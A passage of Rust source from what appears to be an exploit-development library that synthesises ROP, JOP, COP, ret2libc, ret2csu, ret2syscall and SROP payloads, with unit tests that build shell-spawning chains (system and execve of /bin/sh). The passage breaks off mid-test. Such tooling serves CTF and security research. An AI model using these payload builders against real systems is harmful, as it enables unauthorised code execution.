/// `pop rax` and transfers the stack into a buffer the caller controls.
pub fn stack_pivot(ctx: &StrategyContext, new_sp: u64) -> Result<RopChainPlan, RopError> {
    let pivots = ctx
        .gadgets()
        .iter()
        .filter(|g| g.effect.sp_pivot.is_some())
        .count();
    if pivots == 0 {
        return Err(RopError::StrategyUnavailable {
            strategy: SolverStrategy::StackPivot,
            reason: format!(
                "no pivot gadget (xchg rsp, reg / mov rsp, reg / leave) in the gadget set for {}",
                ctx.arch()
            ),
        });
    }
    ctx.require_word(new_sp, "stack pivot target")?;
    let plan = ctx.run_planner(SynthesisGoal::StackPivot { new_sp }, ctx.gadgets().to_vec())?;
    ctx.check_length(&plan)?;
    Ok(plan)
}

// ---------------------------------------------------------------------------
// JOP / COP
// ---------------------------------------------------------------------------

/// Shared body of [`jop`] and [`cop`].
///
/// Sets the argument registers, loads the dispatch register with `target`, and
/// finishes on the indirect-branch gadget. A candidate whose dispatch register is
/// also an argument register is skipped unless the two values coincide, because
/// one register cannot hold both an argument and the destination.
fn indirect_transfer(
    ctx: &StrategyContext,
    target: u64,
    args: &[u64],
    strategy: SolverStrategy,
) -> Result<RopChainPlan, RopError> {
    let is_call = strategy == SolverStrategy::Cop;
    let want = |terminal: &TerminalKind| match (is_call, terminal) {
        (false, TerminalKind::IndirectJmp(reg)) => Some(*reg),
        (true, TerminalKind::IndirectCall(reg)) => Some(*reg),
        _ => None,
    };

    let arg_regs = arg_registers(ctx.arch(), args.len())?;
    let mut candidates: Vec<(&GadgetSummary, Reg)> = ctx
        .gadgets()
        .iter()
        .filter_map(|g| want(&g.effect.terminal).map(|reg| (g, reg)))
        .collect();
    if candidates.is_empty() {
        return Err(RopError::StrategyUnavailable {
            strategy,
            reason: format!(
                "no indirect {} gadget in the gadget set for {}",
                if is_call { "call" } else { "jump" },
                ctx.arch()
            ),
        });
    }
    // Deterministic preference: a dispatch register that is not an argument
    // register first, then the cheapest gadget, then the lowest address.
    candidates.sort_by_key(|(g, reg)| {
        let conflicts = arg_regs
            .iter()
            .position(|arg| arg == reg)
            .map(|index| args.get(index).map(|v| *v != target).unwrap_or(false))
            .unwrap_or(false);
        (conflicts, g.cost, g.address)
    });

    let mut last_conflict: Option<Reg> = None;
    let mut last_error: Option<RopError> = None;
    for (dispatcher, dispatch_reg) in candidates {
        if let Some(index) = arg_regs.iter().position(|arg| arg == &dispatch_reg) {
            if args.get(index).map(|v| *v != target).unwrap_or(false) {
                last_conflict = Some(dispatch_reg);
                continue;
            }
        }
        ctx.require_word(target, "indirect branch target")?;
        ctx.require_word(dispatcher.address, "indirect branch gadget")?;

        let mut need = BTreeMap::new();
        for (reg, value) in arg_regs.iter().zip(args.iter()) {
            ctx.require_word(*value, &format!("argument for {}", reg))?;
            need.insert(*reg, *value);
        }
        need.insert(dispatch_reg, target);

        let setup = if need.is_empty() {
            ctx.new_plan()
        } else {
            match ctx.run_planner(SynthesisGoal::SetRegisters(need), ctx.setup_gadgets()) {
                Ok(plan) => plan,
                Err(err) => {
                    last_error = Some(err);
                    continue;
                }
            }
        };
        if setup.bytes.is_empty() {
            // Nothing loads the dispatch register, so the "chain" would be the
            // single unchained address this strategy exists to avoid.
            last_error = Some(RopError::StrategyUnavailable {
                strategy,
                reason: format!("no gadget can load {} with the branch target", dispatch_reg),
            });
            continue;
        }

        let mut plan = setup;
        // A COP `call` pushes its return address into the dispatcher's own slot,
        // so the callee enters with rsp exactly at this offset. A JOP `jmp` leaves
        // rsp one word past it.
        let plus = if is_call {
            0
        } else {
            ctx.pointer_size() as u64
        };
        enforce_alignment(ctx, &mut plan, plus, true)?;
        plan.stack_consumed = plan.bytes.len();
        plan.add_gadget(dispatcher.clone());
        ctx.check_length(&plan)?;
        return Ok(plan);
    }

    if let Some(reg) = last_conflict {
        return Err(RopError::StrategyUnavailable {
            strategy,
            reason: format!(
                "every indirect {} gadget dispatches through {}, which the call arguments \
                 already occupy",
                if is_call { "call" } else { "jump" },
                reg
            ),
        });
    }
    Err(last_error.unwrap_or(RopError::StrategyUnavailable {
        strategy,
        reason: format!(
            "no indirect {} chain satisfies the constraints",
            if is_call { "call" } else { "jump" }
        ),
    }))
}

/// Synthesizes a register setup followed by an indirect jump.
///
/// A JOP dispatch is a real chain: the destination is loaded into a register by
/// one or more gadgets, and the last gadget's `jmp reg` transfers control. The
/// intended use is a dispatcher gadget that continues the chain from a
/// register-controlled location, which is why the setup is mandatory rather than
/// optional.
pub fn jop(ctx: &StrategyContext, target: u64, args: &[u64]) -> Result<RopChainPlan, RopError> {
    indirect_transfer(ctx, target, args, SolverStrategy::Jop)
}

/// Synthesizes a register setup followed by an indirect call.
///
/// The `call reg` pushes a return address into the dispatcher's own address
/// slot, so the callee's `ret` returns to the instruction after the `call` in the
/// dispatcher, not to a further chain word. A COP chain therefore transfers
/// control once; a caller that needs a continuation should make `target` a
/// dispatcher gadget that ends on a `ret`.
pub fn cop(ctx: &StrategyContext, target: u64, args: &[u64]) -> Result<RopChainPlan, RopError> {
    indirect_transfer(ctx, target, args, SolverStrategy::Cop)
}

// ---------------------------------------------------------------------------
// ORCHESTRATOR
// ---------------------------------------------------------------------------

/// A successfully synthesized chain and the provenance of its plan.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StrategyPlan {
    /// The strategy that produced [`Self::plan`].
    pub strategy: SolverStrategy,
    /// The chain itself.
    pub plan: RopChainPlan,
    /// Strategies that were tried first and failed, in ladder order.
    pub attempts: Vec<(SolverStrategy, RopError)>,
}

impl StrategyPlan {
    /// The strategy that succeeded.
    pub fn strategy(&self) -> SolverStrategy {
        self.strategy
    }

    /// The synthesized chain.
    pub fn plan(&self) -> &RopChainPlan {
        &self.plan
    }

    /// Serialized payload bytes.
    pub fn bytes(&self) -> &[u8] {
        &self.plan.bytes
    }

    /// Failed strategies that were tried before the successful one.
    pub fn failed_attempts(&self) -> &[(SolverStrategy, RopError)] {
        &self.attempts
    }
}

/// Runs the fallback ladder, or one named strategy, over a gadget set.
///
/// Two strategies need information the goal itself does not carry, and both say
/// so plainly instead of guessing:
///
/// * [`SolverStrategy::Ret2Libc`] needs a resolved [`LibcTarget`], set with
/// [`Self::with_libc_target`].
/// * [`SolverStrategy::Ret2Csu`] may need the address of a word that already
/// holds the callee, set with [`Self::with_csu_function_slot`].
///
/// # Example
///
/// ```no_run
/// # use talon::rop::arch::TargetArch;
/// # use talon::rop::semantics::GadgetSummary;
/// # use talon::rop::solver::{ChainConstraints, SynthesisGoal};
/// # use talon::rop::strategies::{LibcTarget, StrategyOrchestrator};
/// # fn demo(gadgets: &[GadgetSummary]) -> Result<(), String> {
/// let orchestrator = StrategyOrchestrator::new(
/// TargetArch::X64,
/// gadgets,
/// ChainConstraints::default(),
/// )
/// .with_libc_target(LibcTarget::new("system", 0x7ffff7c50d60));
///
/// let goal = SynthesisGoal::Call {
/// target: 0x7ffff7c50d60,
/// args: vec![0x404040],
/// };
/// let synthesized = orchestrator.solve(&goal)?;
/// println!("{} -> {} bytes", synthesized.strategy(), synthesized.bytes().len());
/// # Ok(())
/// # }
/// ```
#[derive(Debug, Clone)]
pub struct StrategyOrchestrator<'a> {
    context: StrategyContext<'a>,
    order: Vec<SolverStrategy>,
    libc: Option<LibcTarget>,
    csu_function_slot: Option<u64>,
}

impl<'a> StrategyOrchestrator<'a> {
    /// Creates an orchestrator over an extracted gadget set with the default
    /// ladder.
    pub fn new(
        arch: TargetArch,
        gadgets: &'a [GadgetSummary],
        constraints: ChainConstraints,
    ) -> Self {
        Self {
            context: StrategyContext::new(arch, gadgets, constraints),
            order: DEFAULT_STRATEGY_ORDER.to_vec(),
            libc: None,
            csu_function_slot: None,
        }
    }

    /// Replaces the fallback order.
    pub fn with_order(mut self, order: Vec<SolverStrategy>) -> Self {
        self.order = order;
        self
    }

    /// Selects big-endian word serialization (default is little-endian).
    pub fn with_big_endian(mut self, big_endian: bool) -> Self {
        self.context = self.context.with_big_endian(big_endian);
        self
    }

    /// Supplies the resolved libc function ret2libc should call.
    pub fn with_libc_target(mut self, libc: LibcTarget) -> Self {
        self.libc = Some(libc);
        self
    }

    /// Supplies the pointer slot the `csu` transfer widget reads the callee
    /// address from, for the memory-indirect widget form.
    pub fn with_csu_function_slot(mut self, slot: u64) -> Self {
        self.csu_function_slot = Some(slot);
        self
    }

    /// The context every strategy works against.
    pub fn context(&self) -> &StrategyContext<'a> {
        &self.context
    }

    /// The ladder, in the order it will be tried.
    pub fn order(&self) -> &[SolverStrategy] {
        &self.order
    }

    /// Runs the ladder until a strategy succeeds.
    ///
    /// On total failure the returned error is the most actionable one: the first
    /// failure that is not merely "this strategy does not apply here". A
    /// strategy that reports [`RopError::MissingRegisterTransfer`],
    /// [`RopError::BadByteConflict`], [`RopError::UnalignedStack`] or
    /// [`RopError::LengthExceeded`] has found a real obstacle, and that obstacle
    /// is what the caller needs to see.
    pub fn solve(&self, goal: &SynthesisGoal) -> Result<StrategyPlan, RopError> {
        let mut attempts: Vec<(SolverStrategy, RopError)> = Vec::new();
        let mut applicable = 0usize;
        for &strategy in &self.order {
            if !self.handles(strategy, goal) {
                continue;
            }
            applicable += 1;
            match self.solve_with(strategy, goal) {
                Ok(plan) => {
                    return Ok(StrategyPlan {
                        strategy,
                        plan,
                        attempts,
                    })
                }
                Err(err) => attempts.push((strategy, err)),
            }
        }

        if applicable == 0 {
            return Err(RopError::StrategyUnavailable {
                strategy: SolverStrategy::DirectRop,
                reason: format!("no strategy in {:?} serves the requested goal", self.order),
            });
        }

        let diagnostic = attempts
            .iter()
            .find(|(_, err)| actionable(err).is_some())
            .map(|(_, err)| err.clone())
            .unwrap_or_else(|| attempts[0].1.clone());
        Err(diagnostic)
    }

    /// Runs every applicable strategy and returns the full attempt log, in
    /// ladder order, without stopping at the first success.
    pub fn attempts(
        &self,
        goal: &SynthesisGoal,
    ) -> Vec<(SolverStrategy, Result<RopChainPlan, RopError>)> {
        self.order
            .iter()
            .copied()
            .filter(|strategy| self.handles(*strategy, goal))
            .map(|strategy| (strategy, self.solve_with(strategy, goal)))
            .collect()
    }

    /// Runs exactly one strategy, whatever the ladder says.
    ///
    /// This is the explicit single-strategy entry point: it returns that
    /// strategy's own diagnostic, including [`RopError::StrategyUnavailable`]
    /// with the precondition it lacked.
    pub fn solve_with(
        &self,
        strategy: SolverStrategy,
        goal: &SynthesisGoal,
    ) -> Result<RopChainPlan, RopError> {
        let ctx = &self.context;
        match strategy {
            SolverStrategy::DirectRop => ctx.run_planner(goal.clone(), ctx.gadgets().to_vec()),
            SolverStrategy::Ret2Libc => {
                let (target, args) = call_parts(goal, strategy)?;
                let libc = self
                    .libc
                    .as_ref()
                    .ok_or_else(|| RopError::StrategyUnavailable {
                        strategy,
                        reason: "no libc symbol resolved; set one with with_libc_target"
                            .to_string(),
                    })?;
                if libc.address != target {
                    return Err(RopError::StrategyUnavailable {
                        strategy,
                        reason: format!(
                            "goal target 0x{:x} is not the resolved libc symbol {} at 0x{:x}",
                            target, libc.symbol, libc.address
                        ),
                    });
                }
                ret2libc(ctx, libc, args)
            }
            SolverStrategy::Ret2Csu => {
                let (target, args) = call_parts(goal, strategy)?;
                let pair = detect_csu_pair(ctx.gadgets()).ok_or_else(|| {
                    RopError::StrategyUnavailable {
                        strategy,
                        reason: "no __libc_csu_init widget pair (six-register pop plus \
                                 mov/call transfer) in the gadget set"
                            .to_string(),
                    }
                })?;
                ret2csu(ctx, &pair, target, self.csu_function_slot, args)
            }
            SolverStrategy::Ret2Syscall => match goal {
                SynthesisGoal::Syscall { number, args } => ret2syscall(ctx, *number, args),
                other => Err(wrong_goal(strategy, "Syscall", other)),
            },
            SolverStrategy::Srop => match goal {
                SynthesisGoal::SropExecve { binsh_addr } => srop_execve(ctx, *binsh_addr),
                other => Err(wrong_goal(strategy, "SropExecve", other)),
            },
            SolverStrategy::StackPivot => match goal {
                SynthesisGoal::StackPivot { new_sp } => stack_pivot(ctx, *new_sp),
                other => Err(wrong_goal(strategy, "StackPivot", other)),
            },
            SolverStrategy::Jop => {
                let (target, args) = call_parts(goal, strategy)?;
                jop(ctx, target, args)
            }
            SolverStrategy::Cop => {
                let (target, args) = call_parts(goal, strategy)?;
                cop(ctx, target, args)
            }
        }
    }

    /// Whether `strategy` can serve `goal` at all.
    pub fn handles(&self, strategy: SolverStrategy, goal: &SynthesisGoal) -> bool {
        match strategy {
            SolverStrategy::DirectRop => true,
            SolverStrategy::Ret2Libc
            | SolverStrategy::Ret2Csu
            | SolverStrategy::Jop
            | SolverStrategy::Cop => matches!(goal, SynthesisGoal::Call { .. }),
            SolverStrategy::Ret2Syscall => matches!(goal, SynthesisGoal::Syscall { .. }),
            SolverStrategy::Srop => matches!(goal, SynthesisGoal::SropExecve { .. }),
            SolverStrategy::StackPivot => matches!(goal, SynthesisGoal::StackPivot { .. }),
        }
    }
}

/// Splits a `Call` goal into its target and arguments.
fn call_parts(goal: &SynthesisGoal, strategy: SolverStrategy) -> Result<(u64, &[u64]), RopError> {
    match goal {
        SynthesisGoal::Call { target, args } => Ok((*target, args.as_slice())),
        other => Err(wrong_goal(strategy, "Call", other)),
    }
}

/// The diagnostic for a strategy handed a goal it cannot serve.
fn wrong_goal(strategy: SolverStrategy, served: &str, goal: &SynthesisGoal) -> RopError {
    RopError::StrategyUnavailable {
        strategy,
        reason: format!(
            "{} serves {} goals only, not {}",
            strategy,
            served,
            goal_kind(goal)
        ),
    }
}

/// A short name for a goal, used in diagnostics.
fn goal_kind(goal: &SynthesisGoal) -> &'static str {
    match goal {
        SynthesisGoal::SetRegisters(_) => "SetRegisters",
        SynthesisGoal::Call { .. } => "Call",
        SynthesisGoal::Syscall { .. } => "Syscall",
        SynthesisGoal::WriteMem { .. } => "WriteMem",
        SynthesisGoal::StackPivot { .. } => "StackPivot",
        SynthesisGoal::SropExecve { .. } => "SropExecve",
    }
}

/// Resolves a register name as it appears in a DSL script or a CLI flag.
///
/// Accepts the canonical x86-64 names, their 32-bit spellings, and the
/// positional names of the AArch64, ARM and RISC-V register files (`x0`, `a0`,
/// `s1`), which the engine models as [`Reg::X`].
pub fn reg_from_name(name: &str) -> Option<Reg> {
    let lowered = name.trim().to_ascii_lowercase();
    match lowered.as_str() {
        "rax" | "eax" => Some(Reg::Rax),
        "rbx" | "ebx" => Some(Reg::Rbx),
        "rcx" | "ecx" => Some(Reg::Rcx),
        "rdx" | "edx" => Some(Reg::Rdx),
        "rsi" | "esi" => Some(Reg::Rsi),
        "rdi" | "edi" => Some(Reg::Rdi),
        "rbp" | "ebp" => Some(Reg::Rbp),
        "rsp" | "esp" => Some(Reg::Rsp),
        "r8" => Some(Reg::R8),
        "r9" => Some(Reg::R9),
        "r10" => Some(Reg::R10),
        "r11" => Some(Reg::R11),
        "r12" => Some(Reg::R12),
        "r13" => Some(Reg::R13),
        "r14" => Some(Reg::R14),
        "r15" => Some(Reg::R15),
        "rip" | "eip" | "pc" => Some(Reg::Rip),
        "sp" => Some(Reg::Sp),
        "lr" => Some(Reg::Lr),
        _ => {
            let digits: String = lowered
                .chars()
                .skip(1)
                .take_while(|c| c.is_ascii_digit())
                .collect();
            if digits.is_empty() {
                return None;
            }
            let index = digits.parse::<u8>().ok()?;
            match lowered.as_bytes().first()? {
                b'x' | b'a' | b's' | b'r' => Some(Reg::X(index)),
                _ => None,
            }
        }
    }
}

/// The concrete obstacle a failure represents, if it is one.
fn actionable(err: &RopError) -> Option<&RopError> {
    match err {
        RopError::MissingRegisterTransfer { .. }
        | RopError::BadByteConflict { .. }
        | RopError::UnalignedStack { .. }
        | RopError::LengthExceeded { .. } => Some(err),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rop::extractor::{analyze_bytes_semantic, ExtractionConfig};
    use std::collections::BTreeSet;

    /// Extracts a fixture through the production pipeline with the caps the
    /// strategies need: eight instructions (the csu bank is seven) and JOP
    /// terminators enabled.
    fn extract(arch: TargetArch, base: u64, bytes: &[u8]) -> Vec<GadgetSummary> {
        let cfg = ExtractionConfig::default()
            .with_max_insns(8)
            .with_jop(true)
            .with_syscalls(true)
            .with_dedup(false);
        analyze_bytes_semantic(bytes, base, arch, false, &cfg).expect("extraction")
    }

    fn words(arch: TargetArch, values: &[u64]) -> Vec<u8> {
        let ptr = arch.pointer_size();
        let mut out = Vec::new();
        for value in values {
            out.extend_from_slice(&serialize_word(*value, ptr, false));
        }
        out
    }

    /// Constraints with alignment enforcement off, for tests about layout
    /// rather than about alignment.
    fn relaxed() -> ChainConstraints {
        ChainConstraints {
            stack_alignment: 0,
            ..ChainConstraints::default()
        }
    }

    fn context<'a>(
        arch: TargetArch,
        gadgets: &'a [GadgetSummary],
        constraints: ChainConstraints,
    ) -> StrategyContext<'a> {
        StrategyContext::new(arch, gadgets, constraints)
    }

    // ------------------------------------------------------------ ret2libc

    #[test]
    fn ret2libc_places_sysv_arguments_and_dispatches() {
        // pop rdi ; ret   pop rsi ; ret
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0xc3, 0x5e, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, ChainConstraints::default());
        let libc = LibcTarget::new("system", 0x7fff_f7c5_0d60);
        let bin_sh = 0x0000_0000_0040_4040u64;
        let second = 0x2122_2324_2526_2728u64;

        let plan = ret2libc(&ctx, &libc, &[bin_sh, second]).expect("two-argument libc call");

        assert_eq!(
            plan.gadget_addresses(),
            vec![0x400000, 0x400002],
            "rdi is loaded first, then rsi"
        );
        assert_eq!(plan.stack_consumed, 32, "the setup is four words");
        assert_eq!(
            plan.bytes,
            words(
                TargetArch::X64,
                &[0x400000, bin_sh, 0x400002, second, libc.address]
            ),
            "the callee address is the word the last setup gadget returns into"
        );
        // rsp at the callee's first instruction: 40 bytes, which is 8 mod 16.
        assert_eq!(plan.bytes.len() % 16, 8);
    }

    #[test]
    fn ret2libc_uses_cdecl_stack_arguments_on_x86() {
        // pop eax ; ret   ret   ret
        let gadgets = extract(TargetArch::X86, 0x0804_a000, &[0x58, 0xc3, 0xc3]);
        let ctx = context(TargetArch::X86, &gadgets, ChainConstraints::default());
        let libc = LibcTarget::new("system", 0x0804_b0c0);
        let arg = 0xdead_beefu64;

        let plan = ret2libc(&ctx, &libc, &[arg]).expect("cdecl call");

        // i386 wants esp % 16 == 12 at the callee, where esp points at arg1. The
        // setup is empty (cdecl passes arguments on the stack), so only the two
        // parity slips precede the callee address.
        assert_eq!(
            plan.bytes,
            words(
                TargetArch::X86,
                &[0x0804_a001, 0x0804_a001, libc.address, arg]
            ),
            "two ret slips reach the 12 mod 16 residue, then the callee and its argument"
        );
        assert_eq!(plan.gadget_addresses(), vec![0x0804_a001, 0x0804_a001]);
        assert_eq!(plan.len() % 16, 0, "16 bytes in total");
    }

    #[test]
    fn ret2libc_builds_aarch64_arm_and_riscv_calls() {
        // AArch64: mov w0, #0x1337 ; ret
        let a64 = extract(
            TargetArch::AArch64,
            0x400000,
            &[0xe0, 0x66, 0x82, 0x52, 0xc0, 0x03, 0x5f, 0xd6],
        );
        let plan = ret2libc(
            &context(TargetArch::AArch64, &a64, relaxed()),
            &LibcTarget::new("system", 0x401000),
            &[0x1337],
        )
        .expect("aarch64 call");
        assert_eq!(
            plan.bytes,
            words(TargetArch::AArch64, &[0x400000, 0x401000])
        );

        // ARM: mov r0, #0x42 ; bx lr
        let arm = extract(
            TargetArch::Arm,
            0x400000,
            &[0x42, 0x00, 0xa0, 0xe3, 0x1e, 0xff, 0x2f, 0xe1],
        );
        let plan = ret2libc(
            &context(TargetArch::Arm, &arm, relaxed()),
            &LibcTarget::new("system", 0x40010),
            &[0x42],
        )
        .expect("arm call");
        assert_eq!(plan.bytes, words(TargetArch::Arm, &[0x400000, 0x40010]));

        // RISC-V: addi a0, zero, 0x42 ; ret
        let rv = extract(
            TargetArch::RiscV64,
            0x400000,
            &[0x13, 0x05, 0x20, 0x04, 0x67, 0x80, 0x00, 0x00],
        );
        let plan = ret2libc(
            &context(TargetArch::RiscV64, &rv, relaxed()),
            &LibcTarget::new("system", 0x40010),
            &[0x42],
        )
        .expect("riscv call");
        assert_eq!(plan.bytes, words(TargetArch::RiscV64, &[0x400000, 0x40010]));
    }

    // -------------------------------------------------------------- ret2csu

    /// The `__libc_csu_init` fixture: the six-register argument bank plus a
    /// transfer widget that moves the bank into `rdi/rsi/rdx` and calls through
    /// a register. No `pop rdx` exists anywhere in it.
    fn csu_fixture() -> Vec<GadgetSummary> {
        let mut gadgets = extract(
            TargetArch::X64,
            0x400000,
            &[
                0x5b, 0x5d, 0x41, 0x5c, 0x41, 0x5d, 0x41, 0x5e, 0x41, 0x5f, 0xc3,
            ],
        );
        gadgets.extend(extract(
            TargetArch::X64,
            0x400100,
            &[
                0x4c, 0x89, 0xea, // mov rdx, r13
                0x4c, 0x89, 0xf6, // mov rsi, r14
                0x44, 0x89, 0xff, // mov edi, r15d
                0x41, 0xff, 0xd4, // call r12
            ],
        ));
        gadgets
    }

    #[test]
    fn csu_pair_is_detected_from_the_widget_effects() {
        let gadgets = csu_fixture();
        assert!(
            !gadgets
                .iter()
                .any(|g| g.effect.popped.iter().any(|(reg, _)| *reg == Reg::Rdx)),
            "the fixture must offer no pop rdx"
        );

        let pair = detect_csu_pair(&gadgets).expect("widget pair");
        assert_eq!(pair.addresses(), (0x400000, 0x400100));
        assert_eq!(pair.access, CsuAccess::Direct);
        assert_eq!(pair.call_base, Reg::R12);
        assert_eq!(pair.second_arg_source, Reg::R14);
        assert_eq!(pair.third_arg_source, Reg::R13);
        assert_eq!(
            pair.first_arg_source,
            Reg::R15,
            "the `mov edi, r15d` operand identifies the rdi source"
        );
        assert!(pair.narrow_first_arg);
        assert!(
            !pair.first_arg_transfer_modelled,
            "a 32-bit sub-register move is not a modelled full-width transfer"
        );
    }

    #[test]
    fn csu_pair_builds_a_three_argument_call_without_pop_rdx() {
        let gadgets = csu_fixture();
        let pair = detect_csu_pair(&gadgets).expect("widget pair");
        let ctx = context(TargetArch::X64, &gadgets, ChainConstraints::default());
        let target = 0x7fff_f7c5_0d60u64;
        let args = [0x4141_4141u64, 0x4242_4242, 0x4343_4343];

        let plan = ret2csu(&ctx, &pair, target, None, &args).expect("csu call");

        assert_eq!(
            plan.bytes,
            words(
                TargetArch::X64,
                &[
                    0x400000,    // argument bank
                    0,           // rbx: index of the slot
                    1,           // rbp: one iteration
                    target,      // r12: the callee
                    0x4343_4343, // r13 -> rdx, argument 3
                    0x4242_4242, // r14 -> rsi, argument 2
                    0x4141_4141, // r15 -> edi, argument 1
                    0x400100,    // transfer widget
                ]
            ),
            "the bank is emitted in pop order, then the transfer widget"
        );
        assert_eq!(plan.len(), 64);
        assert_eq!(
            plan.gadgets.last().map(|g| g.effect.terminal),
            Some(TerminalKind::IndirectCall(Reg::R12))
        );
        // The bank's ret leaves rsp at 56 bytes, which is the 8 mod 16 the ABI
        // wants at the callee's first instruction.
        assert_eq!(plan.stack_consumed % 16, 8);
    }

    #[test]
    fn csu_refuses_an_argument_wider_than_the_32_bit_move() {
        let gadgets = csu_fixture();
        let pair = detect_csu_pair(&gadgets).expect("widget pair");
        let ctx = context(TargetArch::X64, &gadgets, relaxed());

        let err = ret2csu(&ctx, &pair, 0x7fff_f7c5_0d60, None, &[0x1_0000_0000])
            .expect_err("edi cannot carry a 64-bit argument");
        match err {
            RopError::StrategyUnavailable { strategy, reason } => {
                assert_eq!(strategy, SolverStrategy::Ret2Csu);
                assert!(reason.contains("32-bit"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    #[test]
    fn csu_refuses_more_than_three_arguments() {
        let gadgets = csu_fixture();
        let pair = detect_csu_pair(&gadgets).expect("widget pair");
        let ctx = context(TargetArch::X64, &gadgets, relaxed());
        let err = ret2csu(&ctx, &pair, 0x401000, None, &[1, 2, 3, 4])
            .expect_err("four arguments do not fit the bank");
        assert!(matches!(
            err,
            RopError::StrategyUnavailable {
                strategy: SolverStrategy::Ret2Csu,
                ..
            }
        ));
    }

    // ---------------------------------------------------------- ret2syscall

    #[test]
    fn ret2syscall_ends_on_the_trap_instruction() {
        let gadgets = extract(
            TargetArch::X64,
            0x400000,
            &[
                0x58, 0xc3, // pop rax ; ret
                0x5f, 0xc3, // pop rdi ; ret
                0x5e, 0xc3, // pop rsi ; ret
                0x5a, 0xc3, // pop rdx ; ret
                0x0f, 0x05, // syscall
            ],
        );
        let ctx = context(TargetArch::X64, &gadgets, relaxed());
        let plan = ret2syscall(&ctx, EXECVE_NR, &[0x404040, 0, 0]).expect("execve syscall");

        let last = plan.gadgets.last().expect("terminal gadget");
        assert_eq!(last.address, 0x400008);
        assert_eq!(last.effect.terminal, TerminalKind::Syscall);
        assert!(
            plan.gadgets
                .iter()
                .all(|g| g.address != 0x400008 || std::ptr::eq(g, last)),
            "a syscall gadget can only be the terminal edge"
        );
        let bytes = plan.bytes.clone();
        for expected in [EXECVE_NR, 0x404040] {
            assert!(
                bytes
                    .windows(8)
                    .any(|w| w == serialize_word(expected, 8, false).as_slice()),
                "the chain must write {:#x}",
                expected
            );
        }
    }

    #[test]
    fn ret2syscall_reports_a_missing_trap_gadget() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, relaxed());
        let err = ret2syscall(&ctx, 59, &[]).expect_err("no syscall instruction in the fixture");
        match err {
            RopError::StrategyUnavailable { strategy, reason } => {
                assert_eq!(strategy, SolverStrategy::Ret2Syscall);
                assert!(reason.contains("syscall"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    // ---------------------------------------------------------------- srop

    #[test]
    fn srop_execve_lays_down_a_complete_sigreturn_frame() {
        // pop rax ; ret   syscall
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3, 0x0f, 0x05]);
        let ctx = context(TargetArch::X64, &gadgets, ChainConstraints::default());
        let bin_sh = 0x404040u64;

        let plan = srop_execve(&ctx, bin_sh).expect("sigreturn one-shot");

        assert_eq!(
            SIGRETURN_FRAME_BYTES, 248,
            "the frame is 31 pointer-sized fields"
        );
        // gadget, the 15 immediate, the syscall dispatch word, then the frame.
        assert_eq!(plan.bytes.len(), 8 + 8 + 8 + SIGRETURN_FRAME_BYTES);
        assert_eq!(
            plan.gadget_addresses(),
            vec![0x400000, 0x400002],
            "rax = 15 comes from the pop, then the syscall gadget is dispatched"
        );

        let field = |name: &str| {
            let offset = plan.srop_frame_offset(name).expect("frame field");
            u64::from_le_bytes(plan.bytes[offset..offset + 8].try_into().unwrap())
        };
        assert_eq!(field("ax"), EXECVE_NR, "the frame performs execve");
        assert_eq!(field("di"), bin_sh, "rdi points at /bin/sh");
        assert_eq!(field("si"), 0);
        assert_eq!(field("dx"), 0);
        assert_eq!(field("ip"), 0x400002, "the frame resumes on the syscall");
        assert_eq!(field("csgsfs") & 0xffff, CODE64_CS);
        assert_eq!(field("flags"), DEFAULT_EFLAGS);
        assert_eq!(
            field("sp"),
            ChainConstraints::default().pad_word,
            "sp is left for the caller to patch"
        );
        // The rt_sigreturn number itself is the popped immediate.
        assert_eq!(
            u64::from_le_bytes(plan.bytes[8..16].try_into().unwrap()),
            RT_SIGRETURN_NR
        );
    }

    #[test]
    fn srop_reports_unsupported_architectures() {
        let gadgets = extract(TargetArch::AArch64, 0x400000, &[0xc0, 0x03, 0x5f, 0xd6]);
        let ctx = context(TargetArch::AArch64, &gadgets, relaxed());
        let err = srop_execve(&ctx, 0x404040).expect_err("no 64-bit x86 frame");
        match err {
            RopError::StrategyUnavailable { strategy, reason } => {
                assert_eq!(strategy, SolverStrategy::Srop);
                assert!(reason.contains("x86_64"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    #[test]
    fn srop_rejects_a_missing_syscall_instruction() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, relaxed());
        let err = srop_execve(&ctx, 0x404040).expect_err("no syscall gadget");
        match err {
            RopError::StrategyUnavailable { strategy, reason } => {
                assert_eq!(strategy, SolverStrategy::Srop);
                assert!(reason.contains("rt_sigreturn"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    // -------------------------------------------------------- stack pivot

    #[test]
    fn stack_pivot_uses_an_xchg_gadget() {
        // pop rax ; ret   xchg rax, rsp ; ret
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3, 0x48, 0x94, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, relaxed());
        let new_sp = 0x7fff_0000_1000u64;

        let plan = stack_pivot(&ctx, new_sp).expect("pivot chain");
        assert_eq!(plan.pivot_target, Some(new_sp));
        assert_eq!(plan.gadget_addresses(), vec![0x400000, 0x400002]);
        assert_eq!(
            plan.bytes,
            words(TargetArch::X64, &[0x400000, new_sp, 0x400002])
        );
    }

    #[test]
    fn stack_pivot_reports_a_missing_pivot_gadget() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, relaxed());
        let err = stack_pivot(&ctx, 0x7fff_0000_1000).expect_err("no pivot in the fixture");
        match err {
            RopError::StrategyUnavailable { strategy, reason } => {
                assert_eq!(strategy, SolverStrategy::StackPivot);
                assert!(reason.contains("pivot"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    // ----------------------------------------------------------- jop / cop

    #[test]
    fn jop_loads_the_dispatch_register_then_jumps() {
        // pop rax ; ret   jmp rax
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3, 0xff, 0xe0]);
